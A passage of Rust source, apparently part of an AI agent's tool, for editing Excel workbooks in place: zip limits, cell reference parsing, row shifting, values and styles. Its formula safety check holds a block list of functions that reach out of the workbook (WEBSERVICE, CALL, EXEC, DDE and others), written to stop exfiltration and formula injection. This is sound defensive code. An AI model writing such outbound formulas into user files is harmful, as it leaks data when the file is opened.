//! Excel (.xlsx) editing in place: edit_xlsx (+ the formula safety rule used by create_xlsx).
//!
//! Like docx_engine: we change only the XML parts an edit needs (the sheets, styles,
//! workbook, rels, content types) and copy every other part byte-for-byte, so charts,
//! pivot tables, images, macros and themes survive. Measured 27 Nov: umya-spreadsheet
//! silently dropped a chart on a plain open+save, which is why this exists.
//!
//! Safety:
//!  - path through Workspace::resolve, size caps (zip bomb), op/cell caps
//!  - text is ALWAYS stored as text (inline string), even "=SUM(..)" (A8 formula injection);
//!    formulas only via an explicit {"formula": ...} and never with web addresses,
//!    external workbooks, DDE or functions that call out (WEBSERVICE, IMAGE, CALL, ...)
//!  - all-or-nothing: built in memory, re-opened as a check, temp file + rename
//!  - optional fingerprint: refuse a file that changed since it was read

use super::xmldom::{self, Doc, El, Node};
use crate::workspace::Workspace;
use serde_json::{json, Value};
use sha2::{Digest, Sha256};
use std::collections::HashMap;
use std::io::{Read, Write};
use std::path::Path;

const MAX_FILE_BYTES: u64 = 50 * 1024 * 1024;
const MAX_PART_BYTES: u64 = 150 * 1024 * 1024;
const MAX_TOTAL_BYTES: u64 = 400 * 1024 * 1024;
const MAX_OPS: usize = 100;
const MAX_CELLS_PER_OP: usize = 50_000;
const MAX_ROW: u32 = 1_048_576;
const MAX_COL: u32 = 16_384;
const MAX_TEXT: usize = 32_767; // Excel's own cell limit
const SS_NS: &str = "http://schemas.openxmlformats.org/spreadsheetml/2006/main";
const R_NS: &str = "http://schemas.openxmlformats.org/officeDocument/2006/relationships";
const RT: &str = "http://schemas.openxmlformats.org/officeDocument/2006/relationships/";

// ================================================================ zip package (same idea as docx_engine)

struct Package {
    entries: Vec<(String, Vec<u8>)>,
}

impl Package {
    fn from_bytes(bytes: &[u8]) -> Result<Package, String> {
        let mut zip = zip::ZipArchive::new(std::io::Cursor::new(bytes))
            .map_err(|_| "Not a valid .xlsx file (not a zip package). Old .xls files are not supported for editing.".to_string())?;
        if zip.len() > 10_000 {
            return Err("The .xlsx has too many parts".into());
        }
        let mut total = 0u64;
        let mut entries = Vec::new();
        for i in 0..zip.len() {
            let mut f = zip.by_index(i).map_err(|e| format!("Broken .xlsx: {}", e))?;
            if f.is_dir() {
                continue;
            }
            let mut data = Vec::new();
            (&mut f).take(MAX_PART_BYTES + 1).read_to_end(&mut data).map_err(|e| format!("Broken .xlsx: {}", e))?;
            total += data.len() as u64;
            if data.len() as u64 > MAX_PART_BYTES || total > MAX_TOTAL_BYTES {
                return Err("The .xlsx unpacks to too much data (possible zip bomb)".into());
            }
            entries.push((f.name().to_string(), data));
        }
        Ok(Package { entries })
    }
    fn get(&self, name: &str) -> Option<&Vec<u8>> {
        self.entries.iter().find(|(n, _)| n.eq_ignore_ascii_case(name)).map(|(_, d)| d)
    }
    fn has(&self, name: &str) -> bool {
        self.get(name).is_some()
    }
    fn set(&mut self, name: &str, data: Vec<u8>) {
        match self.entries.iter_mut().find(|(n, _)| n.eq_ignore_ascii_case(name)) {
            Some(e) => e.1 = data,
            None => self.entries.push((name.to_string(), data)),
        }
    }
    fn remove(&mut self, name: &str) {
        self.entries.retain(|(n, _)| !n.eq_ignore_ascii_case(name));
    }
    fn names(&self) -> Vec<String> {
        self.entries.iter().map(|(n, _)| n.clone()).collect()
    }
    fn xml(&self, name: &str) -> Result<Option<Doc>, String> {
        match self.get(name) {
            None => Ok(None),
            Some(b) => {
                let s = std::str::from_utf8(b).map_err(|_| format!("{} is not UTF-8", name))?;
                xmldom::parse(s).map(Some).map_err(|e| format!("{}: {}", name, e))
            }
        }
    }
    fn to_bytes(&self) -> Result<Vec<u8>, String> {
        let mut w = zip::ZipWriter::new(std::io::Cursor::new(Vec::new()));
        let opts = zip::write::SimpleFileOptions::default().compression_method(zip::CompressionMethod::Deflated);
        let mut order: Vec<&(String, Vec<u8>)> = self.entries.iter().collect();
        order.sort_by_key(|(n, _)| if n == "[Content_Types].xml" { 0 } else { 1 });
        for (n, d) in order {
            w.start_file(n.as_str(), opts).map_err(|e| format!("zip: {}", e))?;
            w.write_all(d).map_err(|e| format!("zip: {}", e))?;
        }
        Ok(w.finish().map_err(|e| format!("zip: {}", e))?.into_inner())
    }
}

pub fn fingerprint_of(bytes: &[u8]) -> String {
    Sha256::digest(bytes).iter().take(6).map(|b| format!("{:02x}", b)).collect()
}

fn write_atomic(path: &Path, bytes: &[u8]) -> Result<(), String> {
    let name = path.file_name().and_then(|n| n.to_str()).unwrap_or("book.xlsx");
    let tmp = path.with_file_name(format!(".~{}.tmp", name));
    std::fs::write(&tmp, bytes).map_err(|e| format!("Failed to write the workbook: {}", e))?;
    if let Err(e) = std::fs::rename(&tmp, path) {
        let _ = std::fs::remove_file(&tmp);
        return Err(format!("Could not save the workbook (is it open in Excel? close it and retry): {}", e));
    }
    Ok(())
}

fn resolve_target(dir: &str, target: &str) -> String {
    if let Some(t) = target.strip_prefix('/') {
        return t.to_string();
    }
    let mut parts: Vec<&str> = dir.split('/').filter(|s| !s.is_empty()).collect();
    for seg in target.split('/') {
        match seg {
            ".." => {
                parts.pop();
            }
            "." | "" => {}
            s => parts.push(s),
        }
    }
    parts.join("/")
}

fn dir_of(part: &str) -> String {
    match part.rfind('/') {
        Some(i) => part[..=i].to_string(),
        None => String::new(),
    }
}

fn rels_path_of(part: &str) -> String {
    let (d, f) = match part.rfind('/') {
        Some(i) => (&part[..=i], &part[i + 1..]),
        None => ("", part),
    };
    format!("{}_rels/{}.rels", d, f)
}

// ================================================================ A1 references

pub fn col_to_num(s: &str) -> Option<u32> {
    if s.is_empty() || s.len() > 3 || !s.chars().all(|c| c.is_ascii_alphabetic()) {
        return None;
    }
    let n = s.to_ascii_uppercase().bytes().fold(0u32, |a, b| a * 26 + (b - b'A' + 1) as u32);
    (n >= 1 && n <= MAX_COL).then_some(n)
}

pub fn num_to_col(mut n: u32) -> String {
    let mut s = Vec::new();
    while n > 0 {
        let r = (n - 1) % 26;
        s.push((b'A' + r as u8) as char);
        n = (n - 1) / 26;
    }
    s.iter().rev().collect()
}

/// "B12" / "$B$12" -> (col 2, row 12)
pub fn parse_cell(s: &str) -> Option<(u32, u32)> {
    let s = s.trim().replace('$', "");
    let split = s.find(|c: char| c.is_ascii_digit())?;
    let col = col_to_num(&s[..split])?;
    let row: u32 = s[split..].parse().ok()?;
    (row >= 1 && row <= MAX_ROW).then_some((col, row))
}

/// "A1:C5" or "B3" -> (c1, r1, c2, r2), normalised
pub fn parse_range(s: &str) -> Option<(u32, u32, u32, u32)> {
    let s = s.trim();
    let (a, b) = match s.split_once(':') {
        Some((a, b)) => (parse_cell(a)?, parse_cell(b)?),
        None => {
            let c = parse_cell(s)?;
            (c, c)
        }
    };
    Some((a.0.min(b.0), a.1.min(b.1), a.0.max(b.0), a.1.max(b.1)))
}

fn cell_name(col: u32, row: u32) -> String {
    format!("{}{}", num_to_col(col), row)
}

fn range_name(c1: u32, r1: u32, c2: u32, r2: u32) -> String {
    if c1 == c2 && r1 == r2 {
        cell_name(c1, r1)
    } else {
        format!("{}:{}", cell_name(c1, r1), cell_name(c2, r2))
    }
}

// ================================================================ formula references (shift rows / rename sheets)

#[derive(Clone, Copy, Debug, PartialEq)]
struct CRef {
    col_abs: bool,
    col: u32,
    row_abs: bool,
    row: u32,
}

impl CRef {
    fn text(&self) -> String {
        format!("{}{}{}{}", if self.col_abs { "$" } else { "" }, num_to_col(self.col), if self.row_abs { "$" } else { "" }, self.row)
    }
}

#[derive(Debug)]
struct RefTok {
    start: usize,
    end: usize,
    sheet: Option<String>,
    a: CRef,
    b: Option<CRef>,
}

fn is_word(c: char) -> bool {
    c.is_alphanumeric() || c == '_' || c == '.'
}

fn parse_cref(ch: &[char], mut j: usize) -> Option<(CRef, usize)> {
    let col_abs = ch.get(j) == Some(&'$');
    if col_abs {
        j += 1;
    }
    let l0 = j;
    while j < ch.len() && ch[j].is_ascii_alphabetic() {
        j += 1;
    }
    let letters: String = ch[l0..j].iter().collect();
    let col = col_to_num(&letters)?;
    let row_abs = ch.get(j) == Some(&'$');
    if row_abs {
        j += 1;
    }
    let d0 = j;
    while j < ch.len() && ch[j].is_ascii_digit() {
        j += 1;
    }
    if j == d0 || j - d0 > 7 {
        return None;
    }
    let row: u32 = ch[d0..j].iter().collect::<String>().parse().ok()?;
    if row == 0 || row > MAX_ROW {
        return None;
    }
    Some((CRef { col_abs, col, row_abs, row }, j))
}

/// Every cell / range reference in a formula (skipping "string literals").
fn scan_refs(f: &str) -> Vec<RefTok> {
    let ch: Vec<char> = f.chars().collect();
    let mut out = Vec::new();
    let mut i = 0;
    while i < ch.len() {
        let c = ch[i];
        if c == '"' {
            i += 1;
            while i < ch.len() {
                if ch[i] == '"' {
                    if ch.get(i + 1) == Some(&'"') {
                        i += 2;
                        continue;
                    }
                    break;
                }
                i += 1;
            }
            i += 1;
            continue;
        }
        let prev_ok = i == 0 || !is_word(ch[i - 1]);
        if !prev_ok {
            i += 1;
            continue;
        }
        let start = i;
        let mut sheet = None;
        let mut j = i;
        let mut word_end = i + 1;
        if c == '\'' {
            let mut k = i + 1;
            let mut name = String::new();
            while k < ch.len() {
                if ch[k] == '\'' {
                    if ch.get(k + 1) == Some(&'\'') {
                        name.push('\'');
                        k += 2;
                        continue;
                    }
                    break;
                }
                name.push(ch[k]);
                k += 1;
            }
            if ch.get(k + 1) == Some(&'!') {
                sheet = Some(name);
                j = k + 2;
            } else {
                i = k + 1;
                continue;
            }
        } else if c.is_alphabetic() || c == '_' || c == '$' {
            let mut k = i;
            while k < ch.len() && (is_word(ch[k]) || (k == i && ch[k] == '$')) {
                k += 1;
            }
            word_end = k.max(i + 1);
            if ch.get(k) == Some(&'!') && c != '$' {
                sheet = Some(ch[i..k].iter().collect());
                j = k + 1;
            }
        } else {
            i += 1;
            continue;
        }
        let parsed = parse_cref(&ch, j).and_then(|(a, e)| {
            let (b, e2) = if ch.get(e) == Some(&':') {
                match parse_cref(&ch, e + 1) {
                    Some((b, e2)) => (Some(b), e2),
                    None => (None, e),
                }
            } else {
                (None, e)
            };
            let next = ch.get(e2).copied();
            if matches!(next, Some(n) if is_word(n) || n == '(' || n == '!') {
                None
            } else {
                Some((a, b, e2))
            }
        });
        match parsed {
            Some((a, b, e)) => {
                out.push(RefTok { start, end: e, sheet, a, b });
                i = e;
            }
            None => i = if sheet.is_some() { j } else { word_end },
        }
    }
    out
}

fn quote_sheet(name: &str) -> String {
    let plain = name.chars().next().map(|c| c.is_alphabetic() || c == '_').unwrap_or(false)
        && name.chars().all(|c| c.is_alphanumeric() || c == '_' || c == '.')
        && parse_cell(name).is_none();
    if plain {
        name.to_string()
    } else {
        format!("'{}'", name.replace('\'', "''"))
    }
}

#[derive(Clone, Copy, Debug)]
enum Shift {
    Insert { at: u32, n: u32 },
    Delete { from: u32, n: u32 },
}

impl Shift {
    fn row(&self, r: u32) -> Option<u32> {
        match *self {
            Shift::Insert { at, n } => Some(if r >= at { (r + n).min(MAX_ROW) } else { r }),
            Shift::Delete { from, n } => {
                if r < from {
                    Some(r)
                } else if r < from + n {
                    None
                } else {
                    Some(r - n)
                }
            }
        }
    }
    fn span(&self, r1: u32, r2: u32) -> Option<(u32, u32)> {
        match *self {
            Shift::Insert { .. } => Some((self.row(r1)?, self.row(r2)?)),
            Shift::Delete { from, n } => {
                let end = from + n - 1;
                let a = if r1 < from { r1 } else if r1 <= end { from } else { r1 - n };
                let b = if r2 < from { r2 } else if r2 <= end { from.checked_sub(1)? } else { r2 - n };
                (b >= a && b >= 1).then_some((a, b))
            }
        }
    }
}

/// Rewrite references to `target` sheet in a formula. `home` = the formula lives on the target sheet.
fn shift_formula(f: &str, target: &str, home: bool, s: Shift) -> String {
    let toks = scan_refs(f);
    if toks.is_empty() {
        return f.to_string();
    }
    let ch: Vec<char> = f.chars().collect();
    let mut out = String::new();
    let mut last = 0;
    for t in toks {
        let applies = match &t.sheet {
            Some(n) => n.eq_ignore_ascii_case(target),
            None => home,
        };
        if !applies {
            continue;
        }
        out.extend(&ch[last..t.start]);
        let prefix = t.sheet.as_ref().map(|n| format!("{}!", quote_sheet(n))).unwrap_or_default();
        let rep = match t.b {
            None => s.row(t.a.row).map(|r| CRef { row: r, ..t.a }.text()),
            Some(b) => s.span(t.a.row.min(b.row), t.a.row.max(b.row)).map(|(r1, r2)| {
                format!("{}:{}", CRef { row: r1, ..t.a }.text(), CRef { row: r2, ..b }.text())
            }),
        };
        match rep {
            Some(r) => out.push_str(&format!("{}{}", prefix, r)),
            None => out.push_str("#REF!"),
        }
        last = t.end;
    }
    out.extend(&ch[last..]);
    out
}

fn rename_in_formula(f: &str, old: &str, new: &str) -> String {
    let toks = scan_refs(f);
    let ch: Vec<char> = f.chars().collect();
    let mut out = String::new();
    let mut last = 0;
    for t in toks {
        if !matches!(&t.sheet, Some(n) if n.eq_ignore_ascii_case(old)) {
            continue;
        }
        out.extend(&ch[last..t.start]);
        let r = match t.b {
            None => t.a.text(),
            Some(b) => format!("{}:{}", t.a.text(), b.text()),
        };
        out.push_str(&format!("{}!{}", quote_sheet(new), r));
        last = t.end;
    }
    out.extend(&ch[last..]);
    out
}

/// "A1:B5 D3" style lists (merges, conditional formats, validations)
fn shift_sqref(sq: &str, s: Shift) -> String {
    sq.split_whitespace()
        .filter_map(|part| {
            let (c1, r1, c2, r2) = parse_range(part)?;
            let (a, b) = s.span(r1, r2)?;
            Some(range_name(c1, a, c2, b))
        })
        .collect::<Vec<_>>()
        .join(" ")
}

// ================================================================ formula safety (A8 + exfiltration)

/// Formulas are only written when explicitly asked for, and never ones that reach out
/// of the workbook: web addresses, other workbooks, DDE, or functions that call out.
pub fn check_formula(f: &str) -> Result<String, String> {
    let f = f.trim().trim_start_matches('=').trim().to_string();
    if f.is_empty() {
        return Err("formula is empty".into());
    }
    if f.chars().count() > 8000 {
        return Err("formula is too long (max 8000 characters)".into());
    }
    let lower = f.to_lowercase();
    if lower.contains("://") || lower.contains("www.") {
        return Err("formulas may not contain web addresses (data could leak when the file is opened)".into());
    }
    // outside "string literals"
    let mut bare = String::new();
    let mut in_str = false;
    for c in f.chars() {
        if c == '"' {
            in_str = !in_str;
        } else if !in_str {
            bare.push(c);
        }
    }
    let up = bare.to_uppercase();
    for bad in ["WEBSERVICE(", "IMAGE(", "CALL(", "REGISTER(", "REGISTER.ID(", "EXEC(", "RTD(", "FILTERXML(", "HYPERLINK(", "INFO("] {
        if up.contains(bad) {
            return Err(format!("{} is not allowed in formulas written by the agent", bad.trim_end_matches('(')));
        }
    }
    if bare.contains('|') {
        return Err("DDE links ('|') are not allowed in formulas".into());
    }
    let mut rest = bare.as_str();
    while let Some(p) = rest.find('[') {
        let seg_end = rest[p..].find(']').map(|e| p + e).unwrap_or(rest.len());
        let seg = rest[p..seg_end].to_lowercase();
        if seg.contains(".xl") || seg.contains(".csv") || seg.contains(":\\") || seg.contains('/') || seg.contains('\\') {
            return Err("formulas may not link to other workbooks or files".into());
        }
        rest = &rest[seg_end.min(rest.len())..];
        if rest.is_empty() {
            break;
        }
        rest = &rest[1.min(rest.len())..];
    }
    Ok(f)
}

// ================================================================ cell values

#[derive(Clone, Debug)]
enum CellVal {
    Text(String),
    Num(f64),
    Bool(bool),
    Clear,
    Formula(String),
    Date(f64),
}

fn days_from_civil(y: i64, m: i64, d: i64) -> i64 {
    let y = if m <= 2 { y - 1 } else { y };
    let era = y.div_euclid(400);
    let yoe = y - era * 400;
    let mp = (m + 9) % 12;
    let doy = (153 * mp + 2) / 5 + d - 1;
    let doe = yoe * 365 + yoe / 4 - yoe / 100 + doy;
    era * 146_097 + doe - 719_468
}

/// "2026-11-27" or "2026-11-27 14:30" -> Excel serial (1900 system)
pub fn date_serial(s: &str) -> Option<f64> {
    let s = s.trim();
    let (d, t) = s.split_once([' ', 'T']).map(|(a, b)| (a, Some(b))).unwrap_or((s, None));
    let p: Vec<i64> = d.split('-').filter_map(|x| x.parse().ok()).collect();
    if p.len() != 3 || !(1900..=9999).contains(&p[0]) || !(1..=12).contains(&p[1]) || !(1..=31).contains(&p[2]) {
        return None;
    }
    let days = days_from_civil(p[0], p[1], p[2]) - days_from_civil(1899, 12, 30);
    let mut frac = 0.0;
    if let Some(t) = t {
        let q: Vec<f64> = t.split(':').filter_map(|x| x.parse().ok()).collect();
        if q.is_empty() || q[0] >= 24.0 {
            return None;
        }
        frac = (q[0] * 3600.0 + q.get(1).unwrap_or(&0.0) * 60.0 + q.get(2).unwrap_or(&0.0)) / 86400.0;
    }
    Some(days as f64 + frac)
}

fn cell_val(v: &Value) -> Result<CellVal, String> {
    Ok(match v {
        Value::Null => CellVal::Clear,
        Value::Bool(b) => CellVal::Bool(*b),
        Value::Number(n) => CellVal::Num(n.as_f64().filter(|f| f.is_finite()).ok_or("number out of range")?),
        Value::String(s) => {
            if s.chars().count() > MAX_TEXT {
                return Err("text is longer than Excel allows (32,767 characters)".into());
            }
            CellVal::Text(s.clone()) // ALWAYS text, even "=..." (A8)
        }
        Value::Object(o) => {
            if let Some(f) = o.get("formula").and_then(|x| x.as_str()) {
                CellVal::Formula(check_formula(f)?)
            } else if let Some(d) = o.get("date").and_then(|x| x.as_str()) {
                CellVal::Date(date_serial(d).ok_or_else(|| format!("date '{}' must look like 2026-11-27 or 2026-11-27 14:30", d))?)
            } else if let Some(t) = o.get("text") {
                CellVal::Text(t.as_str().map(|s| s.to_string()).unwrap_or_else(|| t.to_string()))
            } else if let Some(x) = o.get("value") {
                cell_val(x)?
            } else {
                return Err("a cell object needs \"formula\", \"date\", \"text\" or \"value\"".into());
            }
        }
        Value::Array(_) => return Err("a cell value can't be a list".into()),
    })
}

fn put_value(c: &mut El, v: &CellVal) {
    c.kids.retain(|n| !matches!(n, Node::El(e) if e.name == "f" || e.name == "v" || e.name == "is"));
    c.attrs.retain(|(k, _)| k != "t" && k != "cm" && k != "vm");
    match v {
        CellVal::Clear => {}
        CellVal::Text(s) => {
            c.set_attr("t", "inlineStr");
            c.kids.insert(0, Node::El(El::new("is").c(El::new("t").a("xml:space", "preserve").t(s))));
        }
        CellVal::Num(n) | CellVal::Date(n) => c.kids.insert(0, Node::El(El::new("v").t(&fmt_num(*n)))),
        CellVal::Bool(b) => {
            c.set_attr("t", "b");
            c.kids.insert(0, Node::El(El::new("v").t(if *b { "1" } else { "0" })));
        }
        CellVal::Formula(f) => c.kids.insert(0, Node::El(El::new("f").t(f))),
    }
}

fn fmt_num(n: f64) -> String {
    if n.fract() == 0.0 && n.abs() < 1e15 {
        format!("{}", n as i64)
    } else {
        format!("{}", n)
    }
}

// ================================================================ styles

const FONT_ORDER: &[&str] = &["b", "i", "strike", "condense", "extend", "outline", "shadow", "u", "vertAlign", "sz", "color", "name", "family", "charset", "scheme"];
const STYLES_ORDER: &[&str] = &["numFmts", "fonts", "fills", "borders", "cellStyleXfs", "cellXfs", "cellStyles", "dxfs", "tableStyles", "colors", "extLst"];
const WS_ORDER: &[&str] = &[
    "sheetPr", "dimension", "sheetViews", "sheetFormatPr", "cols", "sheetData", "sheetCalcPr", "sheetProtection",
    "protectedRanges", "scenarios", "autoFilter", "sortState", "dataConsolidate", "customSheetViews", "mergeCells",
    "phoneticPr", "conditionalFormatting", "dataValidations", "hyperlinks", "printOptions", "pageMargins", "pageSetup",
    "headerFooter", "rowBreaks", "colBreaks", "customProperties", "cellWatches", "ignoredErrors", "smartTags", "drawing",
    "legacyDrawing", "legacyDrawingHF", "drawingHF", "picture", "oleObjects", "controls", "webPublishItems", "tableParts", "extLst",
];
const WB_ORDER: &[&str] = &[
    "fileVersion", "fileSharing", "workbookPr", "workbookProtection", "bookViews", "sheets", "functionGroups",
    "externalReferences", "definedNames", "calcPr", "oleSize", "customWorkbookViews", "pivotCaches", "smartTagPr",
    "smartTagTypes", "webPublishing", "fileRecoveryPr", "webPublishObjects", "extLst",
];

fn rank(order: &[&str], n: &str) -> usize {
    order.iter().position(|x| *x == n).unwrap_or(usize::MAX)
}

/// Insert (or replace) `child` where the schema wants it.
fn set_ordered(parent: &mut El, child: El, order: &[&str]) {
    parent.remove_children(&child.name);
    insert_ordered(parent, child, order);
}

fn insert_ordered(parent: &mut El, child: El, order: &[&str]) {
    let mine = rank(order, &child.name);
    let pos = parent.kids.iter().position(|n| matches!(n, Node::El(e) if rank(order, &e.name) > mine)).unwrap_or(parent.kids.len());
    parent.kids.insert(pos, Node::El(child));
}

fn ensure_child<'a>(parent: &'a mut El, name: &str, order: &[&str]) -> &'a mut El {
    if !parent.has(name) {
        insert_ordered(parent, El::new(name), order);
    }
    parent.child_mut(name).unwrap()
}

#[derive(Default, Clone, Debug)]
struct Fmt {
    bold: Option<bool>,
    italic: Option<bool>,
    underline: Option<bool>,
    strike: Option<bool>,
    color: Option<String>,
    size: Option<f64>,
    font: Option<String>,
    fill: Option<String>,
    number_format: Option<String>,
    align: Option<String>,
    valign: Option<String>,
    wrap: Option<bool>,
    border: Option<String>,
}

fn parse_color(c: &str) -> Result<String, String> {
    let s = c.trim().trim_start_matches('#').to_lowercase();
    let named = match s.replace([' ', '_', '-'], "").as_str() {
        "black" => "000000", "white" => "FFFFFF", "red" => "FF0000", "darkred" => "C00000", "green" => "00B050",
        "darkgreen" => "006100", "lightgreen" => "C6EFCE", "blue" => "0070C0", "darkblue" | "navy" => "1F3864",
        "lightblue" => "DDEBF7", "orange" => "ED7D31", "yellow" => "FFFF00", "lightyellow" => "FFF2CC",
        "purple" => "7030A0", "pink" => "FF66CC", "gray" | "grey" => "808080", "lightgray" | "lightgrey" => "D9D9D9",
        _ => "",
    };
    if !named.is_empty() {
        return Ok(named.to_string());
    }
    if s.len() == 6 && s.chars().all(|ch| ch.is_ascii_hexdigit()) {
        return Ok(s.to_uppercase());
    }
    Err(format!("colour '{}' not understood: use a hex code like \"#C00000\" or a basic name", c))
}

/// Friendly names for common formats, else the Excel format code itself.
pub fn number_format_code(s: &str) -> String {
    match s.trim().to_lowercase().replace([' ', '-'], "_").as_str() {
        "currency_pkr" | "pkr" | "rs" | "rupees" => "\"Rs\" #,##0".into(),
        "currency_pkr_2" | "pkr_2" => "\"Rs\" #,##0.00".into(),
        "currency_usd" | "usd" | "dollars" | "currency" => "\"$\"#,##0.00".into(),
        "number" | "integer" | "thousands" => "#,##0".into(),
        "decimal" | "number_2" => "#,##0.00".into(),
        "percent" | "percentage" => "0%".into(),
        "percent_1" => "0.0%".into(),
        "percent_2" => "0.00%".into(),
        "date" => "yyyy-mm-dd".into(),
        "date_long" => "d mmmm yyyy".into(),
        "date_short" | "date_dmy" => "dd/mm/yyyy".into(),
        "datetime" => "yyyy-mm-dd hh:mm".into(),
        "time" => "hh:mm".into(),
        "text" => "@".into(),
        "general" => "General".into(),
        _ => s.trim().to_string(),
    }
}

fn builtin_numfmt(code: &str) -> Option<u32> {
    Some(match code {
        "General" => 0,
        "0" => 1,
        "0.00" => 2,
        "#,##0" => 3,
        "#,##0.00" => 4,
        "0%" => 9,
        "0.00%" => 10,
        "@" => 49,
        _ => return None,
    })
}

fn is_date_format(code: &str, id: u32) -> bool {
    if (14..=22).contains(&id) || (45..=47).contains(&id) {
        return true;
    }
    let mut bare = String::new();
    let mut in_q = false;
    for c in code.chars() {
        if c == '"' {
            in_q = !in_q;
        } else if !in_q {
            bare.push(c.to_ascii_lowercase());
        }
    }
    bare.contains('y') || bare.contains('d') || (bare.contains('m') && bare.contains('h'))
}

impl Fmt {
    fn from_json(v: &Value) -> Result<Fmt, String> {
        let b = |k: &str| v.get(k).and_then(|x| x.as_bool());
        let s = |k: &str| v.get(k).and_then(|x| x.as_str()).map(|x| x.to_string());
        let mut f = Fmt { bold: b("bold"), italic: b("italic"), underline: b("underline"), strike: b("strike"), wrap: b("wrap"), ..Default::default() };
        if let Some(c) = s("color") { f.color = Some(parse_color(&c)?); }
        if let Some(c) = s("fill") { f.fill = Some(if c.eq_ignore_ascii_case("none") { "none".into() } else { parse_color(&c)? }); }
        if let Some(z) = v.get("size").and_then(|x| x.as_f64()) {
            if !(1.0..=409.0).contains(&z) { return Err("size must be 1-409 (points)".into()); }
            f.size = Some(z);
        }
        if let Some(n) = s("font") {
            if n.trim().is_empty() || n.len() > 60 { return Err("font must be a font name".into()); }
            f.font = Some(n.trim().to_string());
        }
        if let Some(n) = s("number_format") {
            let code = number_format_code(&n);
            if code.is_empty() || code.len() > 200 { return Err("number_format not understood".into()); }
            f.number_format = Some(code);
        }
        if let Some(a) = s("align") {
            f.align = Some(match a.to_lowercase().as_str() {
                "left" => "left", "center" | "centre" => "center", "right" => "right", "justify" => "justify", "general" => "general",
                _ => return Err("align must be left, center, right or justify".into()),
            }.into());
        }
        if let Some(a) = s("valign") {
            f.valign = Some(match a.to_lowercase().as_str() {
                "top" => "top", "middle" | "center" => "center", "bottom" => "bottom",
                _ => return Err("valign must be top, middle or bottom".into()),
            }.into());
        }
        if let Some(bd) = s("border") {
            f.border = Some(match bd.to_lowercase().as_str() {
                "thin" | "all" | "yes" => "thin", "medium" => "medium", "thick" => "thick", "none" | "no" => "none",
                _ => return Err("border must be thin, medium, thick or none".into()),
            }.into());
        }
        Ok(f)
    }
    fn is_empty(&self) -> bool {
        self.bold.is_none() && self.italic.is_none() && self.underline.is_none() && self.strike.is_none() && self.color.is_none()
            && self.size.is_none() && self.font.is_none() && self.fill.is_none() && self.number_format.is_none()
            && self.align.is_none() && self.valign.is_none() && self.wrap.is_none() && self.border.is_none()
    }
    fn touches_font(&self) -> bool {
        self.bold.is_some() || self.italic.is_some() || self.underline.is_some() || self.strike.is_some()
            || self.color.is_some() || self.size.is_some() || self.font.is_some()
    }
    fn describe(&self) -> String {
        let mut v = Vec::new();
        for (o, n) in [(self.bold, "bold"), (self.italic, "italic"), (self.underline, "underline"), (self.strike, "strikethrough"), (self.wrap, "wrap text")] {
            if let Some(x) = o { v.push(if x { n.to_string() } else { format!("not {}", n) }); }
        }
        if let Some(c) = &self.color { v.push(format!("text #{}", c)); }
        if let Some(c) = &self.fill { v.push(format!("fill {}", c)); }
        if let Some(s) = self.size { v.push(format!("{} pt", s)); }
        if let Some(f) = &self.font { v.push(f.clone()); }
        if let Some(n) = &self.number_format { v.push(format!("format {}", n)); }
        if let Some(a) = &self.align { v.push(format!("align {}", a)); }
        if let Some(a) = &self.valign { v.push(format!("valign {}", a)); }
        if let Some(b) = &self.border { v.push(format!("border {}", b)); }
        v.join(", ")
    }
}

struct Styles {
    doc: Doc,
    cache: HashMap<(u32, String), u32>,
}

const STYLES_MIN: &str = "<styleSheet xmlns=\"http://schemas.openxmlformats.org/spreadsheetml/2006/main\"><fonts count=\"1\"><font><sz val=\"11\"/><name val=\"Calibri\"/><family val=\"2\"/></font></fonts><fills count=\"2\"><fill><patternFill patternType=\"none\"/></fill><fill><patternFill patternType=\"gray125\"/></fill></fills><borders count=\"1\"><border><left/><right/><top/><bottom/><diagonal/></border></borders><cellStyleXfs count=\"1\"><xf numFmtId=\"0\" fontId=\"0\" fillId=\"0\" borderId=\"0\"/></cellStyleXfs><cellXfs count=\"1\"><xf numFmtId=\"0\" fontId=\"0\" fillId=\"0\" borderId=\"0\" xfId=\"0\"/></cellXfs><cellStyles count=\"1\"><cellStyle name=\"Normal\" xfId=\"0\" builtinId=\"0\"/></cellStyles></styleSheet>";

impl Styles {
    fn list(&mut self, name: &str) -> &mut El {
        let root = &mut self.doc.root;
        if !root.has(name) {
            insert_ordered(root, El::new(name), STYLES_ORDER);
        }
        root.child_mut(name).unwrap()
    }
    fn get(&self, list: &str, i: u32) -> Option<El> {
        self.doc.root.child(list).and_then(|l| l.elems().nth(i as usize)).cloned()
    }
    fn push(&mut self, list: &str, el: El) -> u32 {
        let l = self.list(list);
        // reuse an identical entry if there is one
        let mut s = String::new();
        xmldom::write_el(&el, &mut s);
        for (i, e) in l.elems().enumerate() {
            let mut t = String::new();
            xmldom::write_el(e, &mut t);
            if t == s {
                return i as u32;
            }
        }
        l.kids.push(Node::El(el));
        let n = l.elems().count();
        l.set_attr("count", &n.to_string());
        (n - 1) as u32
    }
    fn numfmt_code(&self, id: u32) -> String {
        if let Some(nf) = self.doc.root.child("numFmts").and_then(|l| l.children("numFmt").find(|n| n.attr("numFmtId") == Some(&id.to_string()))) {
            return nf.attr("formatCode").unwrap_or("").to_string();
        }
        match id { 0 => "General", 1 => "0", 2 => "0.00", 3 => "#,##0", 4 => "#,##0.00", 9 => "0%", 10 => "0.00%", 14 => "m/d/yyyy", 49 => "@", _ => "" }.to_string()
    }
    fn numfmt_id(&mut self, code: &str) -> u32 {
        if let Some(id) = builtin_numfmt(code) {
            return id;
        }
        let l = self.list("numFmts");
        if let Some(nf) = l.children("numFmt").find(|n| n.attr("formatCode") == Some(code)) {
            return nf.attr("numFmtId").and_then(|x| x.parse().ok()).unwrap_or(0);
        }
        let id = l.children("numFmt").filter_map(|n| n.attr("numFmtId")?.parse::<u32>().ok()).max().unwrap_or(163).max(163) + 1;
        l.kids.push(Node::El(El::new("numFmt").a("numFmtId", &id.to_string()).a("formatCode", code)));
        let n = l.elems().count();
        l.set_attr("count", &n.to_string());
        id
    }
    fn xf_date_formatted(&self, s: u32) -> bool {
        let xf = self.get("cellXfs", s);
        let id: u32 = xf.as_ref().and_then(|x| x.attr("numFmtId")).and_then(|x| x.parse().ok()).unwrap_or(0);
        is_date_format(&self.numfmt_code(id), id)
    }
    /// The style index for "cell style `s` + these changes" (added once, then reused).
    fn derive(&mut self, s: u32, f: &Fmt) -> u32 {
        let key = (s, format!("{:?}", f));
        if let Some(&i) = self.cache.get(&key) {
            return i;
        }
